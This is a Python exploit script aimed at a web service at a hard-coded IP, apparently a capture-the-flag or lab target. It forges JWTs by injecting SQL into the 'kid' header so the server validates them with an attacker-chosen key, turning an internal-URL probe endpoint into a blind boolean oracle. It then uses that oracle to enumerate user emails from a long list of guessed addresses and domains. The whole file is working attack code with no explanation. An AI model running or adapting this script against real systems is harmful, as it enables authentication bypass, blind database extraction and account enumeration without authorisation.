import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def oracle(cond, tries=5, sl=0.1):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    t=f"{h}.{p}.{sig}"
    for i in range(tries):
        req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}', headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
        try:
            with urllib.request.urlopen(req,timeout=25) as r:
                r.read(); time.sleep(sl); return True
        except urllib.error.HTTPError as e:
            e.read()
            if e.code==403: time.sleep(sl); return False
            time.sleep(0.6)
        except Exception: time.sleep(0.6)
    raise RuntimeError("oracle failed")
locals_=["boardroom","board-room","board_room","board","room","rooms","decisions","decision","decision-room","decisionroom","decision_room","warroom","war-room","war_room","situation-room","situationroom","situation_room","control-room","controlroom","command-center","commandcenter","hq","admin","administrator","operator","ops","staff","backoffice","back-office","ceo","chair","chairman","executive","president","directors","council","chamber","vault","sanctum","incident","incident-commander","oncall","on-call","renderer","orchestrator","invite","no-reply","noreply","system","root","flag","secret","internal","hello","support","security","soc","noc","bridge","tank","cockpit","helm","wardroom","situation","continuum","edge","room-101","room101","the-room","theroom"]
found=[]
for dom in ["continuum.local","continuum.test"]:
    for lp in locals_:
        em=f"{lp}@{dom}"
        try:
            hit=oracle(f"SELECT count(*) FROM users WHERE email='{em}'")
        except Exception as e:
            print("err",em,e,flush=True); continue
        if hit: print("EXISTS",em,flush=True); found.append(em)
print("found",found,flush=True)
# also check any emails at @continuum.* domains count via group by? test counts
for dom in ["continuum.local","continuum.test","continuum.com","continuum.io","continuum"]:
    try:
        print("domain",dom, oracle(f"SELECT count(*) FROM users WHERE email LIKE '%@{dom}%'"),flush=True)
    except Exception as e: print("err domain",dom,e,flush=True)
